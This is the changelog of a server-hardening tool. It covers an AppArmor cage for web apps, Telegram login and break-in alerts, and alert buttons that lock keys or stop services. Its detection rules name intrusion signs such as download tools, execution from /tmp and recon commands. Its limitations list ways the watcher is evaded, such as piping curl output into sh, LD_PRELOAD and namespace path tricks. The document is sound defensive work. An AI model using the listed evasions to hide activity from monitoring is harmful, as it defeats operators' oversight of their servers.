# Changelog

All notable changes to auto_sec are documented here. Format based on
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/); versioning is
[SemVer](https://semver.org/).

While auto_sec is **pre-1.0**, minor versions (0.x) may include breaking
changes. auto_sec is a personal research project, not a production service — see the
[Disclaimer](README.md#disclaimer) and [RETROSPECTIVE](docs/RETROSPECTIVE.md).

## [Unreleased]

_Nothing yet._

## [0.10.0] - 2026-12-08

### Added

- **The cage for a web app (role 12, opt-in: `cage_enabled: true`).**
  Each app in `cage_sites` runs as a service of auto_sec's own: an
  account of its own without login, systemd's limits, and a short list
  (an AppArmor profile) of what it may start and write. It may start
  `node` and write the folders you name. `mode: report` is the try-out
  (nothing is refused, the list only reports); `mode: refuse` refuses,
  and makes the app's folder read-only for the app. See "The cage for a
  web app" in the README.
  - The plan lists every change. The role never builds an app, never
    changes its code, and never stops or restarts an app that runs. A
    started app must stay up for ten seconds, or it is stopped again
    (M12-2).
  - `secrets`: files like `.env.local` that only root could read get the
    app's group and mode 0640, and stay root's.
  - `cage_log_refused_calls` (default `true`): a system call that
    systemd's limits refuse is still refused, and now leaves one record
    in the audit log (`type=SECCOMP`). It is one setting for all of
    systemd (`/etc/systemd/system.conf.d/90-auto-sec-refused-calls.conf`):
    every service started after it logs its refused calls, not only the
    caged apps. An app that runs already logs them from its next restart
    (a note in the plan). `false` removes auto_sec's file again.
  - It stops before any change when somebody else than root can change
    node, the app's folder or a folder above them or above a writable
    folder (R12-2, R12-5), when a file of its names is not auto_sec's
    (R12-4), and when AppArmor is off or systemd is older than 249
    (R12-1). Files of the app that are not root's, or that everybody may
    write, do not stop it: the plan's notes count them.
  - The settings are checked before any connection: the account's name
    starts with `site-` (never `www-data` or another account that
    something else uses), and `writable` holds neither `.next` nor
    `.next/server` themselves, nor the folder of the program in `start`
    (the app could rewrite what it runs).
  - When a started app does not stay up, M12-2 shows its last log lines
    marked `app> `: the app's own words, not auto_sec's.
  - A new build: remove the app's writable folders first, then build as
    root, then restart. They belong to the app's account, and a build as
    root must not follow its links or trust its cache. The README
    ("After a new build") says how; auto_sec does not check it.
  - Messages: with the break-in alerts on, the watcher reads the
    kernel's audit messages (a third source, `CAP_AUDIT_READ`) and tells
    what a cage reports or refuses ("auto_sec cage alert"), counted per
    app, not one message per event. `auto-sec-breakin cage` lists them.
    No button. The plan of role 12 notes when nothing would tell you.
  - The way back: `-e cage_remove=all` (with `cage_enabled: false`) or
    `-e cage_remove=<names>` takes apps out of their cage. The app must
    be stopped first (R12-10: role 12 never stops an app). Its list is
    unloaded, its unit file, boot link and list go, what its account owns
    in its folders and its `secrets` files are root's again; the helper
    and the setting for refused calls go with the last caged app. The
    account stays. Every change is checked afterwards (M12-3).
    `cage_enabled: false` alone removes nothing; the plan then notes the
    cage that stays. In the folders it gives back, the access lists
    (ACLs) are cleared and nobody but root may write any more; links in
    there stay, and a note counts them (another note when `setfacl` is
    not installed). R12-10 now says: stop the app, run again, and start
    it your own way when you need it up.
  - The report has a line about the cage: for each app what role 12 read
    at the end of its work (runs in its cage, in try-out mode or
    refusing; set up but not running; taken out), and whether it starts
    at boot; or that the cage is off, or that the cage of an earlier run
    stays. The report (layer 10) now runs last, after layers 11 and 12.
  - The plan says when the folder `/etc/systemd/system.conf.d` is new
    (auto_sec makes it for its setting for refused calls, and only then).
    Its totals count a boot link on its own ("N set to start at boot"),
    not among the services "(re)started": nothing is started by it.
  - The break-in watcher also watches systemd's own settings
    (`system.conf`, `user.conf`, their `.d` folders in `/etc/systemd`
    and `/run/systemd`, and the environment generators): a file there
    can hand a setting or an environment to every service. On a server
    that runs the watcher already, its first look after the update
    writes down what is in these new places without a message.
  - Tests of the cage's settings, and a section about role 12 in
    SECURITY.md.
  - An independent security read of role 12 was done before the
    release. It led to the stricter `account` and `writable` checks, the
    marked log lines, the cleaner way back, the build order above, and
    plainer limits in the README and SECURITY.md (how the watcher reads
    the kernel's audit messages, and what a cage message does not
    prove).
  - Not there yet: apps under pm2.

### Changed

- The report (layer 10) is written last, after the CVE watch and the
  cage, so it can say what they did. A run that fails in one of them
  writes no report.

## [0.9.0] - 2026-12-02

**Buttons on the alerts.** Opt-in per server (`detection_buttons: true`,
which needs `detection_enabled: true`), off on `existing` and on `new`.
Until now an alert only told you. Now some alerts have buttons: you
press one in Telegram, say "Yes" with a second tap, and the server ends
that login, stops that service or locks that key. Nothing acts by
itself, and nothing acts before you have seen the message.

### Added

- **Buttons on the alerts (role 08, `detection_buttons: true`).**
  - **Not me**, under a login alert (SSH or the console) and under "a
    login looks around": ends that login's session and the other open
    sessions that used the same key, locks the SSH key that was used,
    and blocks the address for fail2ban's ban time through its `sshd`
    jail, when that jail is active.
  - **Stop \<service\>**, under a break-in alert about a service:
    `systemctl stop`. The service is not disabled.
  - **Lock this key**, under "A new SSH key can log in".
  - No button under logins with `su`, `sudo` or Webmin, under the daily
    message and under problem messages, and none for a service on the
    never-stop list.
  - **Two taps.** The first tap does nothing: the buttons change to
    "Yes: ..." and "No". Only "Yes" within a minute, from the same
    account, does it. A message then says what was done, what could
    not be done, and whose press it was.
  - **Who may press:** the Telegram accounts in
    `detection_buttons_users`; without any, the chat itself when it is
    a private chat with the bot; in a group or a channel nobody, until
    an account is named. A press counts only in the chat of the alerts,
    for an alert this server sent in the last 24 hours, and once.
  - **Locking a key deletes nothing.** Its line in the key file becomes
    a comment that says so. `sudo auto-sec-act undo CODE` puts it back
    and takes the block off the address; `sudo auto-sec-act list` shows
    what was done in the last 30 days.
  - **Never stopped:** SSH and the consoles, a VPN, systemd's own
    units, the network, the firewall, the disks, auto_sec's own units,
    every unit that is not a `.service`, and what you add with
    `detection_buttons_never_stop`. **Never locked:** the quiet keys,
    and what you add with `detection_buttons_never_lock`.
  - Settings: `detection_buttons_users`,
    `detection_buttons_never_stop`, `detection_buttons_never_lock`,
    `detection_buttons_block` (false: "Not me" blocks no address).
- **Three programs, each with rights of its own.** The sender writes
  down what a button would do when the alert goes out. A new service,
  the listener (`auto-sec-buttons.service`), asks Telegram for presses:
  outgoing only, no port is opened, one question at a time. It has
  none of root's special rights, can write into its own two folders
  only, has an empty `/run` of its own, sees of `/proc` the processes
  only (no kernel settings), and cannot reach a local socket
  (so it cannot ask systemd or another service on the server for
  anything). A new program without network, `/usr/local/sbin/auto-sec-act`,
  reads what to do from the sender's record, never from the press, and
  acts through the system's own tools (`systemctl`, `loginctl`,
  `fail2ban-client`). So the part that takes in what people send
  through Telegram can only say "button X was pressed". SECURITY.md has a new section about
  it.
- **One bot for one server.** A Telegram bot can serve the buttons of
  one server only. The plan says so at every run with the buttons on
  (N08-15), and the checker tells you after 10 minutes when another
  program uses the bot.
- **Proof of life.** Every run says `buttons: on, N account(s) may
  press, last answer from Telegram <time>` or `buttons: DEAD (...)`
  (W08-2) in the plan and the report. After an install the listener
  must answer as running, or the run stops (M08-8). The checker also
  tells you when the listener is down, when a pressed button waits and
  is not acted on, and when the listener gets no answer from Telegram.
  The daily message counts the buttons that were pressed.
- **The report** says how many accounts may press (a count, not their
  numbers) and shows the last 10 lines of what the buttons did.
- **Refusals before any change, and before any connection:**
  `detection_buttons: true` without `detection_enabled: true` (R08-11);
  `detection_buttons_remove` together with `detection_buttons: true`, or
  without login alerts on (R08-12); an account that is not a number
  (R08-13), a key that is not a fingerprint (R08-14), a service that is
  not a unit name (R08-15). A file with one of the new names that
  auto_sec did not write stops the run as before (R08-3).
- **Notes in the plan:** nobody can press yet, and how to learn your
  number (N08-12); fail2ban's `sshd` jail is not active, so no address
  will be blocked (N08-13, from a read-only question to fail2ban);
  without break-in alerts only "Not me" appears (N08-14); one bot for
  one server (N08-15). The plan names the accounts that may press by
  their numbers, so your OK for a plan is an OK for exactly these
  accounts.
- **Switching off, and taking out.** `detection_buttons: false`
  switches the buttons off and removes nothing: the settings then say
  `buttons = false`, no alert gets a button, and Telegram is not asked
  for presses (N08-17). `-e detection_buttons_remove=true` takes the
  buttons out and leaves login alerts and break-in alerts working. The
  listener is stopped first, and the acting program finishes an order
  it is working on. What a button did stays: a locked key stays locked
  (N08-16). `-e detection_remove=true` takes the buttons out with
  everything else; `-e detection_breakin_remove=true` leaves them
  alone.
- **Tests.** `tests/detection/semantics`: a new part `t` for the three
  programs (`test_buttons.py`), and four more groups in the role's lab
  tests (a17 to a20: the new values, the plan and its id, an install
  with a real listener against the pretend Telegram, a press, false
  after true, the three removals). `tests/site` and `tests/report` know
  the buttons. No test calls the real Telegram, and in the lab nothing
  is really stopped, ended or blocked.

### Changed

- **`/etc/auto-sec/detect.conf` gets one more line on every server with
  login alerts: `buttons = false`.** So the first run of this release on
  such a server lists the settings file as replaced in its plan, next
  to the new `auto-sec-detect` (and `auto-sec-breakin`, where break-in
  alerts are installed), and starts the sender and the journal reader
  again. The plan's line for the settings now ends with `buttons: off`.
  Nothing else changes on a server without buttons: with that line the
  programs send what 0.8.1 sent.
- Taking login alerts out (`-e detection_remove=true`) also takes the
  buttons out, where they are installed.
- CONTRIBUTING: the rule "role 08 only tells" now names its one
  exception, the acting program, and what must stay true of it.

### Fixed

- **The break-in watcher did not see some SSH keys that the SSH server
  accepts.** Its reader of key files missed a key with a NUL byte right
  behind it; a key with a carriage return, a form feed or a vertical
  tab inside its line; and a key behind line 2000 of a file, behind the
  file's first megabyte, or behind 200 other keys. Such a key gave no
  "A new SSH key can log in" alert. A login with it still gave its
  login alert. The watcher now reads a key line the way OpenSSH reads
  it, and reads every line. A key file that holds more than auto_sec
  reads (its first megabyte, 2000 keys) is told once: "The key file ...
  holds more than auto_sec reads (...): a key further down can log in
  and is not seen here. Look at this file." Checked against OpenSSH
  9.6's own reader (`ssh-keygen -lf`) on 18 made-up files: the reader
  of 0.8.1 missed 7 of them, the new one none. One thing to expect: on
  a server whose key file holds more than 200 keys, the first change of
  that file after the update lists the keys that were never looked at
  as new.
- **One RSA key, two fingerprints.** OpenSSH takes an RSA or DSA key
  whose numbers are written with zero bytes in front, and gives it the
  fingerprint of the plain form. The break-in watcher made the
  fingerprint from the bytes as they stand in the file, so such a line
  was told under a fingerprint that no login alert ever shows. It now
  writes the key the way OpenSSH does first. (The new acting program
  of the buttons does the same: "Lock this key" and "Not me" lock
  every written form of the key.) Checked against `ssh-keygen -lf` of
  OpenSSH 9.6 on made-up RSA and DSA keys in three forms each.
- **A service that had just begun to listen could pass for one that
  does not answer the network.** The break-in watcher kept its answer
  to "does this service answer the network?" for 10 seconds, and its
  list of listening sockets for 5. A command line that such a service
  started in those first seconds was then not a dangerous sign: in the
  learning time it was learned without a word. Now a "no" is kept for 2
  seconds only, and every new answer reads the listening sockets anew.
  Found by the new live test: in one of its runs a request in a
  service's first second got no alert.

### Upgrading

- Nothing of the buttons is installed until you set
  `detection_buttons: true` in the server's `host_vars`. The wizard does
  not ask for it.
- On a server that has login alerts from 0.7 or 0.8, the first run with
  this release replaces `auto-sec-detect` and `detect.conf` (the new
  `buttons` line), and `auto-sec-breakin` where it is installed. It
  restarts the sender, the journal reader and the break-in watcher and
  sends a test message. The plan shows this. No PAM file changes.
- Start with `-e autosec_plan_only=true` and read the plan.
- Before you switch the buttons on: give this server a Telegram bot of
  its own if it shares one with another server that has buttons, and in
  a group or a channel name your account in `detection_buttons_users`.
- Keep the key your auto_sec runs log in with in
  `detection_quiet_ssh_keys`, as before. A quiet login gets no alert and
  so no button, and its key is never locked.

### Known limitations

- You must see the message and press. A button ends what is still
  running; it does not undo what was already done.
- A wrong press on your own login locks your own key and can block your
  own address. Your provider's console is then the way in. The quiet
  keys are never locked.
- Whoever takes over your Telegram account can press. Whoever is root
  on the server can switch the buttons off.
- The listener takes in what people send through Telegram and holds the
  bot's token. It runs as root without root's special rights and is
  shut in tightly, but it is still root: somebody who took it over
  could still stop root's other programs with a signal (the SSH server,
  say). SECURITY.md has the whole list. A listener that does not run
  as root is not built yet.
- The other limits (a password login, two keys in one alert, an order
  that waited more than 10 minutes, 4 buttons under a message) are in
  the README under "Buttons (0.9)".
- The buttons are tested in a lab, and for real on GitHub's runners
  (Ubuntu 22.04 and 24.04: a real login ended, a real key locked, a
  real fail2ban, a real service stopped, a probe inside the listener's
  limits). Telegram is a stand-in in every test. One real Ubuntu 24.04
  server already in use runs them: the listener talks to the real
  Telegram there, and one button was pressed for real ("Lock this
  key", for a key made for the test). "Not me" and "Stop" were not
  pressed on a real server, and Debian was not tried.

## [0.8.1] - 2026-11-30

### Fixed

- **Taking login alerts out could leave one unit marked "failed".** The
  removal (`-e detection_remove=true`) stops the checker and the daily
  message. One of them that was at work in that very second ended with
  a signal, and `systemctl --failed` then listed it, with its file
  already gone. The removal now forgets the failed mark of every unit
  it stopped. Nothing else changes: it was a mark in systemd's list,
  not something that kept running. In 0.7.0 and 0.8.0, `sudo systemctl
  reset-failed auto-sec-check.service auto-sec-alive.service` clears it.
  Found by GitHub's live test of 0.8.0, where one of two runs on Ubuntu
  22.04 hit that second.

## [0.8.0] - 2026-11-30

**Break-in alerts, the second part of the detection rewrite.** Opt-in per
server (`detection_breakin: true`, which needs `detection_enabled: true`),
off on `existing` and on `new`. Login alerts tell you when someone logs
in. A break-in through a hole (a web app, a flaw in installed software)
uses no login. Break-in alerts watch what the server does and tell you on
Telegram. They only tell you; they stop no program and block nothing.

### Added

- **Break-in alerts (role 08, `detection_breakin: true`).** One more
  root service, the break-in watcher (`auto-sec-breakin`). It gives its
  messages to the sender of the login alerts.
  - **Alert 1: a service starts a program.** Dangerous signs are told at
    once, also during the learning time: a service runs a program from
    `/tmp`, `/var/tmp`, `/dev/shm`, `/run/user` or from memory (also a
    script there that is handed to a shell); a service that answers the
    network starts a command line or a download tool for the first
    time; a service that answers the network looks around (`id`,
    `whoami`, `uname` and the like within a minute). After the learning
    time, also "something new": a service starts a program it never
    started before. Each pair of service and program sends one message.
    In the first 10 minutes after a boot "something new" is not an
    alert, because a server starts things at boot that it starts at no
    other time: a note after those minutes names what was new at this
    boot (200 programs at most). Dangerous signs are alerts at any
    time. What systemd itself starts for a service is judged too; a
    start command that it runs as root is kept apart (the learned list
    shows it as `<program> (started by systemd)`).
  - **Alert 2: the places intruders use to come back.** Once a minute:
    SSH keys (also the files the SSH server's `AuthorizedKeysFile`
    names), the SSH server's settings, accounts, administrator groups,
    passwords (changed or not, never the password), sudo rules, cron
    and at jobs, timers, services (also the units users keep in their
    homes), boot links, the files that run at every start or login, and
    the system's hook folders. A file that matches its Debian package is
    an update and sends no message. A file system that an account
    mounts over a watched place is told once: auto_sec cannot look into
    it.
  - **Alert 3: a login looks around.** Many inspection commands within a
    minute. A login with a key on your quiet list sends none.
  - **Commands are shown, passwords are not.** A message shows a command
    with every word hidden that could be a password:
    `mysql -u shop -pS3cretLab99 shop` is shown as
    `mysql -u *** -p*** ***`. Only words that are harmless by their
    shape and place are shown; next to most programs every loose word
    is hidden. `detection_breakin_commands: false` shows only the
    program's path. `sudo auto-sec-breakin show <command>` prints what a
    message would show.
  - How it sees a program start: two kinds of notices from the kernel
    (process events and fanotify). No auditd, no package, no PAM change.
    The notices cannot block or slow a program.
  - Settings: `detection_breakin_learning_days` (7),
    `detection_breakin_commands`, `detection_breakin_recon`,
    `detection_breakin_ignore_units`.
- **The learning time.** For 7 days the watcher writes down which
  service starts which program and sends no "something new". Dangerous
  signs, the watched places and logins that look around send a message
  from the first minute. The report of every run lists what was learned.
- **What your own run changes is told afterwards.** Changes in watched
  places send no alert while an auto_sec run works on detection, while a
  login with a quiet key is in its first 60 minutes, and in the first 15
  minutes after the install. One message lists them as soon as that time
  is over, and the plan and the report list them too (N08-11).
- **Proof of life.** Every run says `break-in alerts: learning until
  <time>`, `on since <day>` or `DEAD since <time>` (W08-2) in the plan
  and the report. The daily message has two more lines. `sudo
  auto-sec-breakin status` on the server. The watcher restarts by
  itself; when it stops, "the watcher was stopped" names it and the
  checker says so again. A watcher that is down does not make login
  alerts "dead".
- **A break-in message that cannot be sent keeps its full text for a
  day**, and says `(sent late: this notice waited since <time>)` when it
  goes out late. (A login alert is kept for 10 minutes, as in 0.7.)
- **Refusals before any change:** `detection_breakin: true` without
  `detection_enabled: true` (R08-9); `detection_breakin_remove` together
  with `detection_breakin: true`, or without login alerts on (R08-10); a
  kernel that does not let auto_sec watch program starts, found by a
  read-only probe (R08-8); and the shape of every new value. A file with
  one of the new names that auto_sec did not write stops the run as
  before (R08-3). Mid-run guard M08-7: the watcher must answer as
  running after the install. Notes N08-9 to N08-11.
- **A way out: `-e detection_breakin_remove=true`** (with
  `detection_breakin: false`). It takes out the watcher, its files and
  what it learned, after one last message, and leaves login alerts
  working. `detection_breakin: false` alone removes nothing (N08-10).
  `-e detection_remove=true` takes out both.
- The report's section 4: a "Break-in alerts" line, what the watcher
  learned so far (up to 40 services), and the watched places that
  changed while no alert was sent.
- Lab tests: `test_breakin.py` (the watcher without a kernel),
  `test_show.py` (the rule that hides passwords), and the role's task
  files with break-in alerts against lab trees (`test_role.py`).

### Changed

- The sender (`auto-sec-detect`) knows break-in notices and sends them
  before login alerts. With break-in alerts on it writes one small file
  per SSH or console login for the watcher (`/var/lib/auto-sec/detect/logins`:
  was this login quiet?), and the checker and the status also watch the
  watcher. Its settings have a new line, `breakin = true` or `false`.
- The plan's line for `/etc/auto-sec/detect.conf` ends with `break-in
  alerts: on` or `off`.
- The report's last line of section 4 no longer says that processes and
  file changes are not checked when break-in alerts are on.
- `detection_recon` is no longer a name "for a later release" (N08-7):
  the alert is `detection_breakin_recon` now.

### Upgrading

- Nothing of break-in alerts is installed until you set
  `detection_breakin: true` in the server's `host_vars`. The wizard does
  not ask for it.
- On a server that has login alerts from 0.7, the first run with 0.8
  replaces `auto-sec-detect` and `detect.conf` (the new `breakin` line),
  restarts the sender and the journal reader and sends a test message.
  The plan shows this. No PAM file changes.
- Start with `-e autosec_plan_only=true` and read the plan.
- Keep the key your auto_sec runs log in with in
  `detection_quiet_ssh_keys`. Without it a run sends a login alert (as
  in 0.7) and now also "is looking around", and its changes to watched
  places come as alerts.
- After the learning days, read the learned list in the report (or
  `sudo auto-sec-breakin learned`) before you trust it.

### Known limitations

- Break-in alerts notice a break-in after its first command, not before,
  and they do not stop it. Whoever is root on the server can switch them
  off. Where a web app runs as root, an intruder is root at once.
- Not seen: an intruder who starts no new program and changes none of
  the watched places; a place to stay that is not on the list; an
  intruder who gets in during the learning days and avoids the dangerous
  signs (what that intruder starts is learned as normal). Programs
  inside containers and programs of a user's own systemd
  (`systemctl --user`) are counted, not judged.
- A known program whose content was changed is not seen: auto_sec
  remembers which file a service starts, not what is in it. Code that
  runs inside a shell or another interpreter the service already uses
  starts no new program and is not seen (a script in the app's own
  folder, `curl ... | sh`, `sh < file`, `source`, `LD_PRELOAD`).
  `sh x.sh` in a service that already uses `sh` is not "a command line"
  again. A service that answers only through a UNIX socket or UDP and is
  not a known server program is not seen as a network service. A
  break-in through the SSH server itself is not covered by the signs for
  network services. A shell that systemd itself starts as root for a
  service is no dangerous sign. A name can be borrowed: a process with a
  view of the file system of its own (a user namespace with its own
  mounts) can put its file at the path of a known program, and who can
  change where a path leads between a start and the watcher's look can
  make a script look like a known one.
- A file system the watcher cannot look into (mounted by an account
  over a watched place, or FUSE, NFS and their like) hides what lies
  behind it; the mount is told once. Keys from an
  `AuthorizedKeysCommand` are not seen. What is new in the first 10
  minutes after a boot comes as a note, not as an alert.
- Independent reviews found ways around the first version of the
  watcher and broke the first version of the rule that hides passwords.
  Both were built again and tried again before the release. More ways
  may exist: break-in alerts make a break-in much harder to hide, not
  impossible.
- A password in a command is shown when it is a loose word and looks
  exactly like a plain file path in a real folder, like an IP address
  (also with a login name in front), like a host name with a known
  ending, like an internet address made of plain words or like a
  switch; when it stands next to a plain system tool (`id`, `ls`, `cat`
  and the like); when it is the value of a switch known as harmless and
  looks like a name (`ssh -p WORD`); when it is the first loose word
  behind a program with sub-commands or stands in a program's place
  (`vault hunter2`); or when it is written as `$NAME` in shell text.
  auto_sec reads a command the way it expects the program to read it; a
  program it reads wrongly can show more than it should. The rule's own
  test: 769 commands with secrets of 164 shapes (125,347 tries, none
  shown outside these limits) and 7,136 made-up passwords in 24 places
  (171,241 tries, nothing shown).
- Your own login without a quiet key also sends "is looking around" when
  you run many inspection commands. An app that starts command lines
  every day sends one message for each new kind in its first days.
- Where it was tested: in the lab, without root (`detection-semantics`):
  the watcher's logic on made-up kernel data and lab trees, the hiding
  rule, the sender, and the role's task files against lab trees on
  ansible-core 2.16 and the current one. For real, as root, on GitHub's
  Ubuntu 22.04 and 24.04 runners (`breakin-live`: kernels 6.8 and 7.0,
  systemd 249 and 255, Python 3.10 and 3.12): the way up from 0.7.0, a
  test web app with a hole that runs an intruder's commands, the
  watched places, a login that looks around, a killed and a stopped
  watcher, both removals; 165 checks on each machine. Measured there
  while a service started 2,000 short programs: 0.12 to 0.20 ms of
  processor time per started program, 22 to 24 MB of memory (52 MB at
  its highest in the whole test), every program counted and no kernel
  notice lost. An earlier lab version of the watcher saw 20,000 of
  20,000 programs under a heavier load. Not tried on the runners: a
  learning time of days, a reboot, months of running. On one real
  Ubuntu 24.04 server already in use (kernel 6.8, with 0.7's login
  alerts on it): plan only, a check run and the real install; the kernel
  probe passed, the watcher runs, the test message and the watcher's
  first message were sent. Its learning time was not over when this
  was written: a "something new" message, a reboot and months of running
  have not been seen on a real server yet. Debian was not tried.
- Not in this release: stopping what an alert shows, judging programs
  inside containers, and servers that check each other.

## [0.7.0] - 2026-11-28

**Login alerts, the first part of the detection rewrite.** Opt-in per
server (`detection_enabled: true`), off on `existing` and on `new`. The
server tells you on Telegram when someone logs in, proves once a day that
it is still alive, and says when the alerts themselves stop. It only
tells you; it ends no session and bans nobody.

### Added

- **Login alerts (role 08, `detection_enabled: true`).** A Telegram
  message for every login that is not on your quiet list: the console,
  SSH, `su`, `sudo -i`, `sudo -s`, `sudo bash` and Webmin.
  - Two sensors. The **login hook**: one `optional` line in
    `/etc/pam.d/common-session` that runs a small script. The script
    writes one small file into a root-only queue and exits. It has a
    1-second limit, so it cannot block a login. The **journal reader**:
    a service that reads the lines `sshd`, `login`, `su` and `sudo`
    write, and Webmin's. It adds the SSH method and key fingerprint, and
    sees `sudo -s` and `sudo bash`.
  - The **sender** joins both into one message per login, bundles
    bursts, retries for 10 minutes, obeys Telegram's "too many requests"
    answer, and then keeps one line per unsent login for the next message.
    No message holds a password, the token or a command's arguments.
  - The quiet list: `detection_quiet_accounts` and
    `detection_quiet_ssh_keys` (fingerprints). Never quiet: a console
    login, a root SSH login with a password or another key, root through
    `su`, `sudo`, Webmin or any other program. `su` and `sudo` started by
    root are counted, not sent.
  - `detection_login_hook: false`: journal reader only, no PAM file is
    touched.
- **Proof of life.** A test message at install and with
  `-e detection_test_alert=true`; the run prints its id. A daily "still
  alive" message with counts (`detection_heartbeat_time`). `sudo
  auto-sec-detect status` on the server. Every run reads that status and
  says `detection: on, last alive message <time>` or `detection: DEAD
  since <time>` (W08-2) in the plan and the report.
- **The watcher's own health.** Every detection service restarts by
  itself. A unit of its own sends "the watcher was stopped" when one
  stops or fails. A checker on a 5-minute timer of its own sends a
  message when a sensor or the sender is down, the hook's line is gone
  from PAM, the queue is stuck, the daily message did not go out or
  messages cannot be sent, and repeats it every hour. The services check
  in turn that the checker's timer runs.
- **The PAM change is made by Debian's own `pam-auth-update`**, never by
  editing a PAM file. The preflight tries it on a copy first (helper
  `auto-sec-pam-check`). The real change runs under the automatic undo
  (the undo guard's new `--pam` mode), with a login test afterwards: `su`
  on the server and a brand-new SSH login.
- **Refusals before any change:** no Telegram token or chat id (R08-1);
  a file with one of auto_sec's names that auto_sec did not write
  (R08-3); python3 or systemd's tools missing (R08-4); a daemon-reload
  would load unit edits of yours (R08-5); the login test needs Ansible's
  ssh connection (R08-6); an earlier undo is pending (R08-7); hand edits
  in the common PAM files (R08-P1, which offers the journal reader
  only); a PAM profile of another package is waiting (R08-P2);
  pam-auth-update, pam_exec or timeout missing, or a pam-auth-update
  without a `--root` option, which would run the trial on the real
  files (R08-P3); the trial does not add exactly the one line (R08-P4);
  a foreign line with the hook's name (R08-P5); a PAM file that reads a
  user's own environment file before the common session lines, which
  would reach the hook as root (R08-P6); the real PAM files changed
  while the trial ran (R08-P7). Mid-run guards M08-1 to M08-6, notes
  N08-1 to N08-8.
- **A way out: `-e detection_remove=true`** (with `detection_enabled:
  false`). The plan lists every file, link and folder that goes. The PAM
  line goes with `pam-auth-update --remove`, under the undo, and the
  common PAM files are then byte for byte what they were before the
  install (the plan says so when something else changed them since).
  `detection_enabled: false` alone removes nothing.
- The plan words `remove` and `stop`, counted on their own in the totals
  line ("16 removed, 5 unit(s) stopped").
- The wizard asks "Turn on login alerts?" (default No), only when
  Telegram is set up, and offers to keep your own key quiet.
- CI jobs `detection-semantics` and `detection-live`; `--pam` cases in
  the guard's unit tests.

### Changed

- The plan's line for role 08 is now `off (detection_enabled: false)`,
  and role 09's `not managed (no change)`. The report's section 4 has a
  "Login alerts" line that states what the run read.
- The undo guard (`auto-sec-ssh-guard`) knows `--pam`: a revert puts the
  PAM files back and reloads nothing. `--ufw` and `--pam` cannot be
  combined.
- The CVE watch's refusal R11-3 (a daemon-reload would load unit edits
  of yours) no longer counts auto_sec's own units. The undo's boot unit
  is updated without a reload, so its edit could have refused a later
  run.

### Upgrading

- Nothing changes until you set `detection_enabled: true`. The run that
  installs login alerts needs `telegram_bot_token` and
  `telegram_chat_id`.
- Put the fingerprint of the key your auto_sec runs log in with into
  `detection_quiet_ssh_keys` (`ssh-keygen -lf key.pub`), or every run
  sends you a message (N08-5).
- Start with `-e autosec_plan_only=true` and read the plan: it shows the
  one PAM line.
- The detectors of 0.1–0.5 are still not removed by auto_sec. See README
  "Removing the 0.1-0.5 detection suite".

### Known limitations

- If the server cannot reach Telegram, no message can tell you so: only
  the missing daily message can. Whoever is root on the server can
  switch login alerts off.
- Where it was tested: in the lab, without root (`detection-semantics`):
  the hook; the real `pam_exec.so` of Ubuntu 22.04 and 24.04 and Debian
  12 and 13; the real `pam-auth-update` of those and of Ubuntu 26.04;
  the journal reader on log lines of those releases; the sender against
  a fake Telegram; and the role's task files against lab trees, with a
  real sender and the real undo script, on ansible-core 2.16 and the
  current one. On GitHub's Ubuntu 22.04 and 24.04 runners
  (`detection-live`, and the guard's `--pam` cases): the install under
  the undo, logins with keys and with passwords, `su`, `sudo -i`,
  `sudo -s`, a console login on a new terminal, a hook that hangs (that
  login took about 1.2 s instead of 0.3 s), a stopped sender, an undone
  PAM change, and removal byte for byte. On one real Ubuntu 24.04 server
  already in use: plan only, a check run and the real install; the test
  message arrived, and so did the alert for a real console login.
  Debian 12 and 13 ran in the lab only.
- Ubuntu 26.04: its `pam_exec.so` could not be loaded in the lab (it
  needs a newer C library than the lab has), so the hook's line is
  untested with it. Its `timeout` is a new program (uutils). In the lab
  it ended a hanging hook after 1 second as well, but it does not end a
  process the hook started (the hook starts none).
- Ubuntu 22.04's `pam-auth-update` cannot try a new profile on a copy.
  There the trial of the profile runs at apply time, under the undo
  (N08-6).
- Of the log lines the journal reader matches, the SSH lines were
  captured from real OpenSSH 8.9, 9.2 and 9.6 in the lab. The lines of
  `login`, `su`, `sudo` and Webmin were written from the format strings
  in each release's own program, not captured. `sudo-rs` (Ubuntu 26.04's
  default sudo) writes another line; it is matched from its source, not
  from a run.
- Not in this release: alerts about what someone does after a login, and
  servers that check each other.

## [0.6.1] - 2026-11-22

### Added

- **"The hosting provider may know root's password"** (role 01, note
  `N01-R1`). On many cloud servers the provider's panel sets root's
  password through cloud-init, when the server is made and at every
  password reset in the panel, so the provider's systems hold it. Every
  run now reads the day root's password was last changed, and the days on
  which cloud-init set a password for root: the days its log names root,
  and the days its mark shows the password step ran while the log does
  not say for whom. A run whose log names no root does not count. If the
  password was not changed on a later day, the plan shows a note and the
  report a line, with the advice to change it inside the server with
  `passwd`. Where root can also log in over SSH with a password, the note
  says so.
- **"root's password is empty"** (role 01, note `N01-R2`): a note in the
  plan and a line in the report. With the default settings of Ubuntu and
  Debian, anyone at the server's console, and any account on the server
  with `su`, can then become root without a password.
- Both checks only read, and never the hash. auto_sec never changes or
  locks root's password: the provider's console is the way back in after
  a lockout. Tested in the lab (`tests/base/semantics`). On GitHub's
  Ubuntu 22.04 and 24.04 runners the check ran as root
  (`full-adopt-live`); root's password is locked there, so only the
  "locked" answer ran live. On one real Ubuntu 24.04 server with
  cloud-init 26.1, the scan and a full run gave what that server's own
  records show: no note, because the password was changed after
  cloud-init set it.
- **fail2ban for slow scanners, opt-in per server
  (`fail2ban_slow_scanners: true`).** A scanner that tries one SSH
  password every few minutes never reaches the `sshd` jail's limit. Off
  by default on `existing` and on `new`. It also works with
  `fail2ban_hardening_enabled: keep` on an installed fail2ban.
  - `sshd-slow`: the `sshd` jail's failed logins, counted over a day
    (6 in 1 day, banned for 1 week; `fail2ban_slow_sshd`).
  - `recidive`: 3 bans by the other jails in 1 week, banned for 4 weeks
    on all ports (`fail2ban_slow_recidive`). Left out when you have your
    own, when fail2ban does not log to a file, when its ban action is
    another firewall tool than the `sshd` jail's (N03-F9), or with
    `fail2ban_slow_recidive_enabled: false`.
  - A longer memory: `dbpurgeage` is at least `fail2ban_slow_dbpurgeage`
    (30 days), set in the running fail2ban without a restart.
  - Two files of auto_sec's own: `jail.d/00-autosec-slow.conf` and
    `fail2ban.d/00-autosec.conf`. fail2ban is reloaded, never restarted.
    The run then proves that no jail lost a ban and that fail2ban's PID
    is the same.
  - The new jails ignore what your `sshd` jail ignores, plus
    `office_static_ip` and `fail2ban_ignore_ips` (N03-F12 when the
    computer you run it from is not exempt). `bantime` may be `-1`.
  - Refusals before any change: fail2ban is not installed (R03-F8); a
